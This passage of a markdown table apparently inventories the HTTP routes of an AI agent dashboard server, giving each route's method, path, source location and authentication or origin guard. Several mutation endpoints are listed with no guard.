| POST | `/api/artifacts/:slug/unshare` | `src/dashboard/server/routes/artifacts.ts:299` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/autopreso/start` | `src/dashboard/server/routes/autopreso.ts:36` | requireTrustedOrigin |
| POST | `/api/autopreso/back-to-staging` | `src/dashboard/server/routes/autopreso.ts:53` | requireTrustedOrigin |
| POST | `/api/autopreso/session/reset` | `src/dashboard/server/routes/autopreso.ts:64` | requireTrustedOrigin |
| GET | `/api/backend-restart-recovery` | `src/dashboard/server/routes/backend-restart-recovery.ts:27` | none |
| POST | `/api/backend-restart-recovery/resume-all` | `src/dashboard/server/routes/backend-restart-recovery.ts:33` | validateOrigin |
| POST | `/api/backend-restart-recovery/dismiss` | `src/dashboard/server/routes/backend-restart-recovery.ts:49` | validateOrigin |
| GET | `/api/backlog/sequence` | `src/dashboard/server/routes/backlog.ts:69` | none |
| POST | `/api/backlog/sequence/regenerate` | `src/dashboard/server/routes/backlog.ts:163` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/backlog/sequence/gate` | `src/dashboard/server/routes/backlog.ts:219` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/backlog/sequence/planning` | `src/dashboard/server/routes/backlog.ts:267` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/backlog/forecast` | `src/dashboard/server/routes/backlog.ts:307` | delegate(request) |
| POST | `/api/backlog/sequence/labels` | `src/dashboard/server/routes/backlog.ts:383` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/backlog/issue-state` | `src/dashboard/server/routes/backlog.ts:414` | delegate(request) |
| POST | `/api/backlog/sequence/clear` | `src/dashboard/server/routes/backlog.ts:454` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/backlog/sequencer-status` | `src/dashboard/server/routes/backlog.ts:480` | none |
| GET | `/api/claude-code/status` | `src/dashboard/server/routes/claude-code.ts:30` | delegate(request) |
| POST | `/api/claude-code/upgrade` | `src/dashboard/server/routes/claude-code.ts:60` | rejectInvalidOrigin |
| GET | `/api/cliproxy/status` | `src/dashboard/server/routes/cliproxy.ts:112` | none |
| GET | `/api/cliproxy/accounts` | `src/dashboard/server/routes/cliproxy.ts:137` | delegate(request) |
| POST | `/api/cliproxy/restart` | `src/dashboard/server/routes/cliproxy.ts:156` | delegate(request) |
| GET | `/api/cloister/status` | `src/dashboard/server/routes/cloister.ts:68` | none |
| POST | `/api/cloister/start` | `src/dashboard/server/routes/cloister.ts:81` | none |
| POST | `/api/cloister/stop` | `src/dashboard/server/routes/cloister.ts:95` | none |
| POST | `/api/cloister/emergency-stop` | `src/dashboard/server/routes/cloister.ts:111` | none |
| POST | `/api/cloister/brake` | `src/dashboard/server/routes/cloister.ts:143` | none |
| POST | `/api/cloister/resume-spawns` | `src/dashboard/server/routes/cloister.ts:171` | none |
| GET | `/api/cloister/spawn-status` | `src/dashboard/server/routes/cloister.ts:185` | none |
| GET | `/api/cloister/config` | `src/dashboard/server/routes/cloister.ts:198` | none |
| PUT | `/api/cloister/config` | `src/dashboard/server/routes/cloister.ts:209` | none |
| GET | `/api/cloister/close-out` | `src/dashboard/server/routes/cloister.ts:230` | none |
| PUT | `/api/cloister/close-out` | `src/dashboard/server/routes/cloister.ts:241` | none |
| GET | `/api/cloister/close-out/disk` | `src/dashboard/server/routes/cloister.ts:267` | none |
| POST | `/api/cloister/close-out/cleanup` | `src/dashboard/server/routes/cloister.ts:278` | none |
| GET | `/api/cloister/agents/health` | `src/dashboard/server/routes/cloister.ts:289` | none |
| GET | `/api/settings/codex-auth` | `src/dashboard/server/routes/codex-auth.ts:152` | none |
| POST | `/api/settings/codex-reauth` | `src/dashboard/server/routes/codex-auth.ts:178` | rejectInvalidOrigin |
| POST | `/api/settings/codex-reauth/status` | `src/dashboard/server/routes/codex-auth.ts:216` | rejectInvalidOrigin |
| GET | `/api/color-themes` | `src/dashboard/server/routes/color-themes.ts:35` | none |
| PUT | `/api/color-themes/selection` | `src/dashboard/server/routes/color-themes.ts:44` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/color-themes/import/preview` | `src/dashboard/server/routes/color-themes.ts:72` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/color-themes` | `src/dashboard/server/routes/color-themes.ts:115` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/color-themes/:id` | `src/dashboard/server/routes/color-themes.ts:135` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/command-deck/activity/:issueId` | `src/dashboard/server/routes/command-deck.ts:190` | delegate(request) |
| GET | `/api/command-deck/planning/:issueId` | `src/dashboard/server/routes/command-deck.ts:604` | delegate(request) |
| POST | `/api/command-deck/planning/:issueId/status-review` | `src/dashboard/server/routes/command-deck.ts:796` | none |
| POST | `/api/command-deck/planning/:issueId/upload` | `src/dashboard/server/routes/command-deck.ts:1052` | none |
| POST | `/api/command-deck/planning/:issueId/sync-discussions` | `src/dashboard/server/routes/command-deck.ts:1100` | none |
| POST | `/api/command-deck/planning/:issueId/init` | `src/dashboard/server/routes/command-deck.ts:1261` | none |
| GET | `/api/command-deck/projects` | `src/dashboard/server/routes/command-deck.ts:1302` | none |
| GET | `/api/commands` | `src/dashboard/server/routes/commands.ts:69` | delegate(request) |
| GET | `/api/computer-use/status` | `src/dashboard/server/routes/computer-use.ts:54` | none |
| POST | `/api/computer-use/setup` | `src/dashboard/server/routes/computer-use.ts:60` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/computer-use/settings` | `src/dashboard/server/routes/computer-use.ts:80` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/computer-use/release` | `src/dashboard/server/routes/computer-use.ts:102` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/computer-use/open-permission` | `src/dashboard/server/routes/computer-use.ts:117` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/connectors/exchange` | `src/dashboard/server/routes/connectors.ts:291` | delegate(request) |
| POST | `/api/connectors/pairing` | `src/dashboard/server/routes/connectors.ts:302` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/connectors` | `src/dashboard/server/routes/connectors.ts:314` | rejectUnauthorizedDashboardRequest |
| DELETE | `/api/connectors/self` | `src/dashboard/server/routes/connectors.ts:325` | delegate(request) |
| GET | `/api/connectors/self` | `src/dashboard/server/routes/connectors.ts:334` | delegate(request) |
| DELETE | `/api/connectors/:id` | `src/dashboard/server/routes/connectors.ts:343` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/connectors/requests/:id` | `src/dashboard/server/routes/connectors.ts:357` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/connectors/notices` | `src/dashboard/server/routes/connectors.ts:369` | rejectUnauthorizedDashboardRequest |
| POST | `/api/connectors/requests/:id/dismiss` | `src/dashboard/server/routes/connectors.ts:380` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/context/layers` | `src/dashboard/server/routes/context.ts:660` | none |
| POST | `/api/context/preview` | `src/dashboard/server/routes/context.ts:669` | none |
| PUT | `/api/context/layers` | `src/dashboard/server/routes/context.ts:683` | none |
| POST | `/api/context/sync` | `src/dashboard/server/routes/context.ts:709` | none |
| GET | `/api/conversations/:name/attachments/:file` | `src/dashboard/server/routes/conversation-attachments.ts:21` | validateOrigin |
| GET | `/api/conversations/:name/bookmarks` | `src/dashboard/server/routes/conversation-bookmarks.ts:25` | validateOrigin |
| PUT | `/api/conversations/:name/bookmarks/:messageId` | `src/dashboard/server/routes/conversation-bookmarks.ts:41` | validateOrigin |
| DELETE | `/api/conversations/:name/bookmarks/:messageId` | `src/dashboard/server/routes/conversation-bookmarks.ts:75` | validateOrigin |
| POST | `/api/conversations/:name/companion-terminal/open` | `src/dashboard/server/routes/conversation-companion-terminal.ts:102` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/conversations/:name/companion-terminal/close` | `src/dashboard/server/routes/conversation-companion-terminal.ts:118` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/conversations/:name/diffs` | `src/dashboard/server/routes/conversation-diffs.ts:43` | validateOrigin |
| GET | `/api/conversations/:name/diffs/full` | `src/dashboard/server/routes/conversation-diffs.ts:61` | validateOrigin |
| GET | `/api/conversations/:name/diffs/vs-main` | `src/dashboard/server/routes/conversation-diffs.ts:82` | validateOrigin |
| GET | `/api/conversations/:name/diffs/:turnId` | `src/dashboard/server/routes/conversation-diffs.ts:103` | validateOrigin |
| GET | `/api/conversations/:name/changes` | `src/dashboard/server/routes/conversation-diffs.ts:125` | validateOrigin |
| GET | `/api/conversations/:name/changes/lines` | `src/dashboard/server/routes/conversation-diffs.ts:151` | validateOrigin |
| GET | `/api/conversations/:name/kickoff` | `src/dashboard/server/routes/conversation-kickoff.ts:20` | validateOrigin |
| POST | `/api/conversations/:name/kickoff` | `src/dashboard/server/routes/conversation-kickoff.ts:38` | validateOrigin |
| POST | `/api/conversations/:name/message/cancel` | `src/dashboard/server/routes/conversation-message-cancel.ts:14` | validateOrigin |
| POST | `/api/conversations/:id/permission` | `src/dashboard/server/routes/conversation-permission.ts:13` | validateOrigin |
| GET | `/api/conversations/:name/preview-ports` | `src/dashboard/server/routes/conversation-preview-ports.ts:72` | none |
| GET | `/api/conversations/:name/pull-requests` | `src/dashboard/server/routes/conversation-pull-requests.ts:41` | validateOrigin |
| POST | `/api/conversations/:name/pull-requests` | `src/dashboard/server/routes/conversation-pull-requests.ts:49` | validateOrigin |
| DELETE | `/api/conversations/:name/pull-requests` | `src/dashboard/server/routes/conversation-pull-requests.ts:78` | validateOrigin |
| POST | `/api/conversations/:name/pull-requests/sync` | `src/dashboard/server/routes/conversation-pull-requests.ts:92` | validateOrigin |
| GET | `/api/pull-requests` | `src/dashboard/server/routes/conversation-pull-requests.ts:105` | validateOrigin |
| GET | `/api/pull-requests/conversations` | `src/dashboard/server/routes/conversation-pull-requests.ts:113` | validateOrigin |
| POST | `/api/conversations/:name/release` | `src/dashboard/server/routes/conversation-pull.ts:98` | delegate(request) |
| GET | `/api/conversations/:name/release/transfer/:transferId` | `src/dashboard/server/routes/conversation-pull.ts:109` | delegate(request) |
| POST | `/api/conversations/:name/release/undo` | `src/dashboard/server/routes/conversation-pull.ts:124` | delegate(request) |
| POST | `/api/conversations/:name/release/complete` | `src/dashboard/server/routes/conversation-pull.ts:134` | delegate(request) |
| POST | `/api/conversations/:name/reclaim` | `src/dashboard/server/routes/conversation-pull.ts:144` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/linked-conversations/pull` | `src/dashboard/server/routes/conversation-pull.ts:156` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/linked-conversations/pull/:pullId` | `src/dashboard/server/routes/conversation-pull.ts:172` | none |
| GET | `/api/conversations/:name/scheduled-messages` | `src/dashboard/server/routes/conversation-scheduled-messages.ts:42` | validateOrigin |
| POST | `/api/conversations/:name/scheduled-messages` | `src/dashboard/server/routes/conversation-scheduled-messages.ts:62` | validateOrigin |
| PATCH | `/api/conversations/:name/scheduled-messages/:id` | `src/dashboard/server/routes/conversation-scheduled-messages.ts:86` | validateOrigin |
| DELETE | `/api/conversations/:name/scheduled-messages/:id` | `src/dashboard/server/routes/conversation-scheduled-messages.ts:112` | validateOrigin |
| GET | `/api/conversations/:name/schedules` | `src/dashboard/server/routes/conversation-schedules.ts:40` | validateOrigin |
| POST | `/api/conversations/:name/schedules` | `src/dashboard/server/routes/conversation-schedules.ts:54` | validateOrigin |
| PATCH | `/api/conversations/:name/schedules/:id` | `src/dashboard/server/routes/conversation-schedules.ts:82` | validateOrigin |
| DELETE | `/api/conversations/:name/schedules/:id` | `src/dashboard/server/routes/conversation-schedules.ts:110` | validateOrigin |
| GET | `/api/settings/conversation-search/reindex-estimate` | `src/dashboard/server/routes/conversation-search-reindex.ts:60` | delegate(request) |
| POST | `/api/settings/conversation-search/reindex` | `src/dashboard/server/routes/conversation-search-reindex.ts:86` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/settings/conversation-search/reindex-progress` | `src/dashboard/server/routes/conversation-search-reindex.ts:147` | none |
| GET | `/api/conversations/:name/skills` | `src/dashboard/server/routes/conversation-skills.ts:84` | validateOrigin |
| POST | `/api/conversations/:name/skills` | `src/dashboard/server/routes/conversation-skills.ts:98` | validateOrigin |
| POST | `/api/self/skills` | `src/dashboard/server/routes/conversation-skills.ts:114` | delegate(request) |
| GET | `/api/conversations/:name/subagents/:agentId/input` | `src/dashboard/server/routes/conversation-subagent-input.ts:31` | none |
| POST | `/api/conversations/:name/subagents/:agentId/input` | `src/dashboard/server/routes/conversation-subagent-input.ts:32` | none |
| POST | `/api/conversations/triage` | `src/dashboard/server/routes/conversation-triage.ts:32` | validateOrigin |
| GET | `/api/conversations/auto-settle-on-merge` | `src/dashboard/server/routes/conversation-triage.ts:73` | validateOrigin |
| POST | `/api/conversations/auto-settle-on-merge` | `src/dashboard/server/routes/conversation-triage.ts:84` | validateOrigin |
| GET | `/api/conversations/triage/auto-settle` | `src/dashboard/server/routes/conversation-triage.ts:98` | validateOrigin |
| PUT | `/api/conversations/triage/auto-settle` | `src/dashboard/server/routes/conversation-triage.ts:109` | validateOrigin |
| POST | `/api/conversations/retrospective` | `src/dashboard/server/routes/conversations-retrospective.ts:21` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/conversations` | `src/dashboard/server/routes/conversations.ts:209` | validateOrigin |
| GET | `/api/conversations/pending-input` | `src/dashboard/server/routes/conversations.ts:241` | validateOrigin |
| GET | `/api/conversations/archived` | `src/dashboard/server/routes/conversations.ts:256` | validateOrigin |
| GET | `/api/conversations/:id` | `src/dashboard/server/routes/conversations.ts:272` | validateOrigin |
| GET | `/api/conversations/:name/handoff-doc` | `src/dashboard/server/routes/conversations.ts:289` | validateOrigin |
| POST | `/api/conversations` | `src/dashboard/server/routes/conversations.ts:307` | validateOrigin |
| POST | `/api/conversations/:name/stop` | `src/dashboard/server/routes/conversations.ts:334` | validateOrigin |
| POST | `/api/conversations/:name/clear-fork-state` | `src/dashboard/server/routes/conversations.ts:350` | validateOrigin |
| POST | `/api/conversations/:name/resume` | `src/dashboard/server/routes/conversations.ts:361` | delegate(request) |
| POST | `/api/conversations/:name/switch-model` | `src/dashboard/server/routes/conversations.ts:382` | validateOrigin |
| POST | `/api/conversations/:name/thinking-level` | `src/dashboard/server/routes/conversations.ts:405` | validateOrigin |
| POST | `/api/conversations/:name/compact` | `src/dashboard/server/routes/conversations.ts:428` | validateOrigin |
| POST | `/api/conversations/:name/abort` | `src/dashboard/server/routes/conversations.ts:450` | validateOrigin |
| GET | `/api/conversations/:name/messages` | `src/dashboard/server/routes/conversations.ts:472` | validateOrigin |
| GET | `/api/conversations/:name/tool-body/:toolUseId` | `src/dashboard/server/routes/conversations.ts:495` | validateOrigin |
| GET | `/api/conversations/:name/message-locator` | `src/dashboard/server/routes/conversations.ts:512` | validateOrigin |
| POST | `/api/conversations/:name/upload-image` | `src/dashboard/server/routes/conversations.ts:535` | validateOrigin |
| POST | `/api/conversations/:name/delete-image` | `src/dashboard/server/routes/conversations.ts:590` | validateOrigin |
| POST | `/api/conversations/:name/message` | `src/dashboard/server/routes/conversations.ts:613` | validateOrigin |
| POST | `/api/conversations/:id/codex-approval` | `src/dashboard/server/routes/conversations.ts:653` | validateOrigin |
| POST | `/api/conversations/:id/pane-choice` | `src/dashboard/server/routes/conversations.ts:673` | validateOrigin |
| POST | `/api/conversations/:id/pi-ask-answer` | `src/dashboard/server/routes/conversations.ts:696` | validateOrigin |
| POST | `/api/conversations/:name/delivery-method` | `src/dashboard/server/routes/conversations.ts:714` | validateOrigin |
| POST | `/api/conversations/:name/control-ack` | `src/dashboard/server/routes/conversations.ts:737` | delegate(request) |
| PATCH | `/api/conversations/:name` | `src/dashboard/server/routes/conversations.ts:759` | validateOrigin |
| PATCH | `/api/conversations/:name/move` | `src/dashboard/server/routes/conversations.ts:783` | validateOrigin |
| DELETE | `/api/conversations/:name` | `src/dashboard/server/routes/conversations.ts:809` | validateOrigin |
| POST | `/api/conversations/:name/archive` | `src/dashboard/server/routes/conversations.ts:828` | validateOrigin |
| POST | `/api/conversations/:name/unarchive` | `src/dashboard/server/routes/conversations.ts:845` | validateOrigin |
| POST | `/api/conversations/restart-all` | `src/dashboard/server/routes/conversations.ts:866` | validateOrigin |
| POST | `/api/conversations/:name/favorite` | `src/dashboard/server/routes/conversations.ts:878` | validateOrigin |
| DELETE | `/api/conversations/:name/favorite` | `src/dashboard/server/routes/conversations.ts:904` | validateOrigin |
| POST | `/api/conversations/:name/summary-fork` | `src/dashboard/server/routes/conversations.ts:930` | validateOrigin |
| POST | `/api/conversations/:name/plan-action` | `src/dashboard/server/routes/conversations.ts:945` | validateOrigin |
| POST | `/api/conversations/:name/retitle` | `src/dashboard/server/routes/conversations.ts:964` | validateOrigin |
| GET | `/api/conversations/:name/about` | `src/dashboard/server/routes/conversations.ts:985` | validateOrigin |
| GET | `/api/costs/request-digest` | `src/dashboard/server/routes/costs-digest.ts:13` | delegate(request) |
| GET | `/api/costs/summary` | `src/dashboard/server/routes/costs.ts:56` | delegate(request) |
| GET | `/api/costs/by-issue` | `src/dashboard/server/routes/costs.ts:130` | none |
| POST | `/api/costs/rebuild` | `src/dashboard/server/routes/costs.ts:143` | none |
| POST | `/api/costs/deduplicate` | `src/dashboard/server/routes/costs.ts:173` | none |
| GET | `/api/costs/stream` | `src/dashboard/server/routes/costs.ts:191` | delegate(request) |
| GET | `/api/costs/trends` | `src/dashboard/server/routes/costs.ts:227` | delegate(request) |
| GET | `/api/costs/by-model` | `src/dashboard/server/routes/costs.ts:249` | delegate(request) |
| GET | `/api/costs/issue/:id` | `src/dashboard/server/routes/costs.ts:269` | none |
| GET | `/api/costs/by-agent` | `src/dashboard/server/routes/costs.ts:293` | delegate(request) |
| POST | `/api/costs/sync-wal` | `src/dashboard/server/routes/costs.ts:311` | none |
| POST | `/api/costs/reconcile` | `src/dashboard/server/routes/costs.ts:383` | none |
| GET | `/api/costs/experiments` | `src/dashboard/server/routes/costs.ts:400` | none |
| GET | `/api/costs/background` | `src/dashboard/server/routes/costs.ts:412` | delegate(request) |
| OPTIONS | `/api/dashboard/session` | `src/dashboard/server/routes/dashboard-session.ts:60` | validateOrigin |
| POST | `/api/dashboard/session` | `src/dashboard/server/routes/dashboard-session.ts:76` | validateOrigin |
| GET | `/api/issues/:id/deft` | `src/dashboard/server/routes/deft.ts:114` | none |
| GET | `/api/issues/:id/deft/review-cycle` | `src/dashboard/server/routes/deft.ts:133` | none |
| GET | `/api/deft/issues` | `src/dashboard/server/routes/deft.ts:151` | none |
| POST | `/api/issues/:id/pipeline` | `src/dashboard/server/routes/deft.ts:206` | validateOrigin |
| POST | `/api/issues/:id/deft/escalations/:escId/resolve` | `src/dashboard/server/routes/deft.ts:240` | validateOrigin |
| POST | `/api/issues/:id/deft/scopes/signoff` | `src/dashboard/server/routes/deft.ts:282` | validateOrigin |
| GET | `/api/diffs/compare` | `src/dashboard/server/routes/diff-compare.ts:67` | validateOrigin |
| GET | `/api/diffs/refs` | `src/dashboard/server/routes/diff-compare.ts:88` | validateOrigin |
| GET | `/api/agents/:agentId/diffs` | `src/dashboard/server/routes/diffs.ts:36` | validateOrigin |
| GET | `/api/agents/:agentId/diffs/:turnId` | `src/dashboard/server/routes/diffs.ts:85` | validateOrigin |
| GET | `/api/agents/:agentId/diffs/full` | `src/dashboard/server/routes/diffs.ts:140` | validateOrigin |
| GET | `/api/agents/:agentId/diffs/vs-main` | `src/dashboard/server/routes/diffs.ts:203` | validateOrigin |
| POST | `/api/agents/:agentId/diffs/test-checkpoint` | `src/dashboard/server/routes/diffs.ts:248` | validateOrigin |
| POST | `/api/directory/join` | `src/dashboard/server/routes/directory-approval.ts:56` | delegate(request) |
| POST | `/api/directory/joins/:requestId/accept` | `src/dashboard/server/routes/directory-approval.ts:78` | none |
| POST | `/api/directory/joins/:requestId/reject` | `src/dashboard/server/routes/directory-approval.ts:93` | none |
| POST | `/api/directory/approvals/:requestId/open` | `src/dashboard/server/routes/directory-approval.ts:108` | none |
| POST | `/api/directory/approvals/:requestId/approve` | `src/dashboard/server/routes/directory-approval.ts:122` | none |
| POST | `/api/directory/approvals/:requestId/reject` | `src/dashboard/server/routes/directory-approval.ts:138` | none |
| POST | `/api/directory/forget` | `src/dashboard/server/routes/directory-approval.ts:153` | delegate(request) |
| GET | `/api/directory` | `src/dashboard/server/routes/directory.ts:33` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/stats` | `src/dashboard/server/routes/discovered-sessions.ts:236` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions` | `src/dashboard/server/routes/discovered-sessions.ts:249` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/search` | `src/dashboard/server/routes/discovered-sessions.ts:343` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/cost` | `src/dashboard/server/routes/discovered-sessions.ts:398` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/:id` | `src/dashboard/server/routes/discovered-sessions.ts:415` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/:id/messages` | `src/dashboard/server/routes/discovered-sessions.ts:440` | rejectUnauthorizedDashboardRequest |
| POST | `/api/discovered-sessions/:id/enrich` | `src/dashboard/server/routes/discovered-sessions.ts:489` | rejectUnauthorizedDashboardRequest |
| POST | `/api/discovered-sessions/scan` | `src/dashboard/server/routes/discovered-sessions.ts:569` | rejectUnauthorizedDashboardRequest |
| POST | `/api/discovered-sessions/enrich` | `src/dashboard/server/routes/discovered-sessions.ts:660` | rejectUnauthorizedDashboardRequest |
| POST | `/api/discovered-sessions/embed` | `src/dashboard/server/routes/discovered-sessions.ts:746` | rejectUnauthorizedDashboardRequest |
| GET | `/api/discovered-sessions/config` | `src/dashboard/server/routes/discovered-sessions.ts:795` | none |
| PUT | `/api/discovered-sessions/config` | `src/dashboard/server/routes/discovered-sessions.ts:814` | rejectUnauthorizedDashboardRequest |
| POST | `/api/discovered-sessions/test-connection` | `src/dashboard/server/routes/discovered-sessions.ts:840` | rejectUnauthorizedDashboardRequest |
| GET | `/api/disk-alert` | `src/dashboard/server/routes/disk-alert.ts:11` | none |
| GET | `/api/environment` | `src/dashboard/server/routes/environment.ts:53` | none |
| GET | `/events/stream` | `src/dashboard/server/routes/events.ts:127` | delegate(request) |
| GET | `/events/version` | `src/dashboard/server/routes/events.ts:276` | none |
| GET | `/api/explorer/edit-workspaces/:workspaceId` | `src/dashboard/server/routes/explorer-edit-workspaces.ts:181` | delegate(request) |
| GET | `/api/explorer/edit-workspaces/:workspaceId/changes` | `src/dashboard/server/routes/explorer-edit-workspaces.ts:194` | delegate(request) |
| POST | `/api/explorer/edit-workspaces/:workspaceId/pr` | `src/dashboard/server/routes/explorer-edit-workspaces.ts:207` | delegate(request) |
| POST | `/api/explorer/edit-workspaces/:workspaceId/merge` | `src/dashboard/server/routes/explorer-edit-workspaces.ts:220` | delegate(request) |
| POST | `/api/explorer/edit-workspaces/:workspaceId/discard` | `src/dashboard/server/routes/explorer-edit-workspaces.ts:233` | delegate(request) |
| GET | `/api/explorer/download` | `src/dashboard/server/routes/explorer.ts:219` | delegate(request) |
| POST | `/api/explorer/upload` | `src/dashboard/server/routes/explorer.ts:230` | delegate(request) |
| GET | `/api/registry/features` | `src/dashboard/server/routes/feature-registry.ts:23` | none |
| GET | `/api/fleet/issues/:id/activity` | `src/dashboard/server/routes/fleet-awareness.ts:167` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/search` | `src/dashboard/server/routes/fleet-awareness.ts:180` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/needs-you` | `src/dashboard/server/routes/fleet-awareness.ts:194` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/projects` | `src/dashboard/server/routes/fleet-projects.ts:98` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/projects/source` | `src/dashboard/server/routes/fleet-projects.ts:196` | rejectUnauthorizedDashboardRequest |
| POST | `/api/fleet/projects/add-here` | `src/dashboard/server/routes/fleet-projects.ts:209` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/fleet/projects/add-jobs/:jobId` | `src/dashboard/server/routes/fleet-projects.ts:221` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/projects/local-source` | `src/dashboard/server/routes/fleet-projects.ts:235` | rejectUnauthorizedDashboardRequest |
| POST | `/api/fleet/projects/add-there` | `src/dashboard/server/routes/fleet-projects.ts:251` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/fleet/settings-compare/:machine` | `src/dashboard/server/routes/fleet-settings.ts:106` | rejectUnauthorizedDashboardRequest |
| GET | `/api/fleet/usage` | `src/dashboard/server/routes/fleet-usage.ts:173` | rejectUnauthorizedDashboardRequest |
| POST | `/api/fleet/placement` | `src/dashboard/server/routes/fleet-work.ts:469` | delegate(request) |
| POST | `/api/fleet/conversations` | `src/dashboard/server/routes/fleet-work.ts:487` | none |
| POST | `/api/fleet/workers` | `src/dashboard/server/routes/fleet-work.ts:500` | none |
| POST | `/api/fleet/workers/:id/stop` | `src/dashboard/server/routes/fleet-work.ts:513` | none |
| POST | `/api/fleet/issues/:id/start` | `src/dashboard/server/routes/fleet-work.ts:526` | none |
| GET | `/api/fleet/machines` | `src/dashboard/server/routes/fleet-work.ts:540` | rejectUnauthorizedDashboardRequest |
| GET | `/api/flywheel/status` | `src/dashboard/server/routes/flywheel.ts:252` | none |
| GET | `/api/flywheel/state` | `src/dashboard/server/routes/flywheel.ts:260` | none |
| GET | `/api/flywheel/report` | `src/dashboard/server/routes/flywheel.ts:268` | none |
| GET | `/api/flywheel/stats` | `src/dashboard/server/routes/flywheel.ts:276` | requireTrustedOrigin |
| POST | `/api/flywheel/start` | `src/dashboard/server/routes/flywheel.ts:297` | none |
| POST | `/api/flywheel/pause` | `src/dashboard/server/routes/flywheel.ts:303` | none |
| POST | `/api/flywheel/resume` | `src/dashboard/server/routes/flywheel.ts:309` | none |
| POST | `/api/flywheel/stop` | `src/dashboard/server/routes/flywheel.ts:315` | none |
| POST | `/api/flywheel/abort` | `src/dashboard/server/routes/flywheel.ts:321` | none |
| POST | `/api/flywheel/report` | `src/dashboard/server/routes/flywheel.ts:327` | none |
| GET | `/api/fs/list-dirs` | `src/dashboard/server/routes/fs.ts:20` | rejectUnauthorizedDashboardRequest |
| GET | `/api/github/identities` | `src/dashboard/server/routes/github-identities.ts:13` | none |
| GET | `/api/github-quota` | `src/dashboard/server/routes/github-quota.ts:11` | none |
| GET | `/api/harness-auto-update` | `src/dashboard/server/routes/harness-auto-update.ts:12` | none |
| POST | `/api/memory/inject` | `src/dashboard/server/routes/hooks.ts:424` | hasDashboardInternalToken |
| POST | `/api/memory/session/start` | `src/dashboard/server/routes/hooks.ts:449` | hasDashboardInternalToken |
| POST | `/api/memory/turn` | `src/dashboard/server/routes/hooks.ts:490` | hasDashboardInternalToken |
| POST | `/api/hooks/permission-event` | `src/dashboard/server/routes/hooks.ts:516` | none |
| POST | `/api/hooks/user-prompt-submit` | `src/dashboard/server/routes/hooks.ts:649` | hasDashboardInternalToken |
| POST | `/api/hooks/turn-complete` | `src/dashboard/server/routes/hooks.ts:692` | hasDashboardInternalToken |
| GET | `/api/foo` | `src/dashboard/server/routes/http-handler.ts:9` | none |
| POST | `/api/internal/events` | `src/dashboard/server/routes/internal-events.ts:103` | delegate(request) |
| POST | `/api/internal/events/append-once` | `src/dashboard/server/routes/internal-events.ts:138` | delegate(request) |
| GET | `/api/internal/events/latest` | `src/dashboard/server/routes/internal-events.ts:175` | delegate(request) |
| GET | `/api/internal/events/stream` | `src/dashboard/server/routes/internal-events.ts:188` | delegate(request) |
| GET | `/api/issues/:id` | `src/dashboard/server/routes/issue-read.ts:33` | none |
| GET | `/api/issues` | `src/dashboard/server/routes/issues.ts:210` | delegate(request) |
| GET | `/api/issues/:id/verification` | `src/dashboard/server/routes/issues.ts:265` | none |
| POST | `/api/issues/:issueId/close` | `src/dashboard/server/routes/issues.ts:294` | none |
| POST | `/api/issues/:id/start-planning` | `src/dashboard/server/routes/issues.ts:312` | delegate(request) |
| POST | `/api/issues/:id/abort-planning` | `src/dashboard/server/routes/issues.ts:338` | none |
| POST | `/api/issues/:id/complete-planning` | `src/dashboard/server/routes/issues.ts:358` | delegate(request) |
| POST | `/api/issues/:id/abort` | `src/dashboard/server/routes/issues.ts:385` | none |
| POST | `/api/issues/:id/reset` | `src/dashboard/server/routes/issues.ts:402` | none |
| POST | `/api/issues/:id/cancel` | `src/dashboard/server/routes/issues.ts:420` | none |
| POST | `/api/issues/:id/reopen` | `src/dashboard/server/routes/issues.ts:438` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/issues/:id/restart-from-plan` | `src/dashboard/server/routes/issues.ts:463` | none |
| POST | `/api/issues/:id/move-status` | `src/dashboard/server/routes/issues.ts:481` | none |
| POST | `/api/issues/:id/cleanup-workspace` | `src/dashboard/server/routes/issues.ts:500` | none |
| POST | `/api/issues/:id/deep-wipe` | `src/dashboard/server/routes/issues.ts:513` | none |
| POST | `/api/issues/:id/copy-settings` | `src/dashboard/server/routes/issues.ts:527` | none |
| POST | `/api/issues/:id/close-out` | `src/dashboard/server/routes/issues.ts:539` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/issues/bulk-close-out` | `src/dashboard/server/routes/issues.ts:576` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/issues/:id/prd` | `src/dashboard/server/routes/issues.ts:592` | none |
| GET | `/api/issues/:id/tasks` | `src/dashboard/server/routes/issues.ts:608` | none |
| GET | `/api/issues/:id/planning-state` | `src/dashboard/server/routes/issues.ts:629` | none |
